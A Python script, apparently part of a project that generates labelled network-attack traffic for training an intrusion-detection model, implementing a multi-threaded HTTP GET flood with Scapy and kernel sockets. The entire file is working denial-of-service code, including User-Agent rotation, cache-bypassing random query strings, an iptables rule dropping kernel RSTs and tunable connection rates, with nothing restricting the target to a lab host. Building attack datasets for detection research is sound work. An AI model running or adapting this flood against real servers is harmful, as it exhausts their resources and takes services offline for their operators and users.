"""
HTTP Flood generator (application layer) — Scapy.

Each worker repeatedly opens a connection, sends one or more HTTP GET requests
and starts again; the victim's Apache answers every request, so its resources
are exhausted. Two kinds of connections are mixed (see --socket-share):
  - Scapy  : handshake built packet by packet (SYN -> SYN-ACK -> ACK), GETs,
             then RST+ACK
  - socket : the Kali kernel's real TCP stack (like LOIC / HULK), the responses
             are read and the connection is closed normally with FIN
so the model learns the flood behaviour, not one way of closing connections.

Because Scapy (not the Kali kernel) owns these connections, the kernel's own
RSTs are dropped with iptables during the attack (removed automatically).

Examples (on Kali, from the repo root):
  sudo python3 traffic_gen/httpflood.py --session httpflood_01 --rate 100 --duration 60
  sudo python3 traffic_gen/httpflood.py --session httpflood_02 --rate 300 --workers 16 --requests 5
  sudo python3 traffic_gen/httpflood.py --session httpflood_03 --rate 30 --random-paths   # low and slow
"""
import http.client
import random
import threading
import time

from common import (RateLimiter, base_parser, check_environment, drop_kernel_rst,
                    random_profile, write_label)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "curl/8.11.0",
    "python-requests/2.32.3",
]
PATHS = ["/", "/index.html", "/icons/ubuntu-logo.png"]


def pick_path(args):
    if args.random_paths:
        return f"/?id={random.getrandbits(32)}"          # bypasses caches
    return random.choice(PATHS)


def http_request(host, path):
    return (f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
            "Accept: */*\r\n"
            "Connection: keep-alive\r\n\r\n").encode()


def one_connection(sock, IP, TCP, args):
    """One Scapy TCP connection with N HTTP requests. Returns the number of requests sent."""
    sport = random.randint(1024, 65535)
    isn = random.getrandbits(32)
    ttl, window, options = random_profile()
    syn = IP(dst=args.target, ttl=ttl) / TCP(sport=sport, dport=args.dport, flags="S", seq=isn,
                                             window=window, options=options)
    synack = sock.sr1(syn, timeout=1, verbose=0)
    if synack is None or TCP not in synack or (int(synack[TCP].flags) & 0x12) != 0x12:
        return 0
    seq, ack = isn + 1, synack[TCP].seq + 1
    sock.send(IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="A", seq=seq, ack=ack))
    for _ in range(args.requests):
        data = http_request(args.target, pick_path(args))
        sock.send(IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="PA",
                                            seq=seq, ack=ack) / data)
        seq += len(data)
    time.sleep(0.02)                                       # let Apache start answering
    sock.send(IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="RA", seq=seq, ack=ack))
    return args.requests


def socket_connection(args):
    """One kernel TCP connection with N keep-alive requests, closed with FIN."""
    conn = http.client.HTTPConnection(args.target, args.dport, timeout=3)
    try:
        for _ in range(args.requests):
            conn.request("GET", pick_path(args), headers={"User-Agent": random.choice(USER_AGENTS)})
            conn.getresponse().read()
        return args.requests
    except OSError:
        return 0
    finally:
        conn.close()


def worker(args, stop_at, counters, lock):
    from scapy.all import IP, TCP, conf
    sock = conf.L3socket(iface=args.iface)
    limiter = RateLimiter(args.rate / args.workers)
    try:
        while time.time() < stop_at and not counters["stop"]:
            if random.random() < args.socket_share:
                sent = socket_connection(args)
            else:
                sent = one_connection(sock, IP, TCP, args)
            with lock:
                counters["connections"] += 1
                counters["requests"] += sent
                counters["failed"] += 0 if sent else 1
            limiter.wait()
    finally:
        sock.close()


def main():
    p = base_parser("Scapy HTTP flood generator (label: HTTP_Flood)", default_duration=60)
    p.add_argument("--dport", type=int, default=80)
    p.add_argument("--rate", type=float, default=100, help="connections per second (all workers)")
    p.add_argument("--workers", type=int, default=8, help="parallel threads")
    p.add_argument("--requests", type=int, default=1, help="HTTP requests per connection")
    p.add_argument("--random-paths", action="store_true", help="random query string on every request")
    p.add_argument("--socket-share", type=float, default=0.3,
                   help="fraction of connections made with the kernel's TCP stack (0-1)")
    args = p.parse_args()
    src = check_environment(args)

    counters = {"connections": 0, "requests": 0, "failed": 0, "stop": False}
    lock = threading.Lock()
    start = time.time()
    stop_at = start + args.duration
    print(f"[httpflood] {src} -> {args.target}:{args.dport}, {args.rate} conn/s, "
          f"{args.workers} workers, {args.requests} req/conn, {args.duration}s")
    try:
        with drop_kernel_rst(args.target, args.dport):
            threads = [threading.Thread(target=worker, args=(args, stop_at, counters, lock), daemon=True)
                       for _ in range(args.workers)]
            for t in threads:
                t.start()
            while any(t.is_alive() for t in threads):
                time.sleep(0.5)
    except KeyboardInterrupt:
        counters["stop"] = True
        print("\n[httpflood] stopping...")
        time.sleep(1.5)
    finally:
        stop = time.time()
        print(f"[httpflood] {counters['connections']} connections, {counters['requests']} requests, "
              f"{counters['failed']} failed handshakes in {stop - start:.1f}s")
        write_label(args, "HTTP_Flood", src, start, stop, "httpflood",
                    f"rate={args.rate} workers={args.workers} requests={args.requests} "
                    f"random_paths={args.random_paths} socket_share={args.socket_share}")


if __name__ == "__main__":
    main()
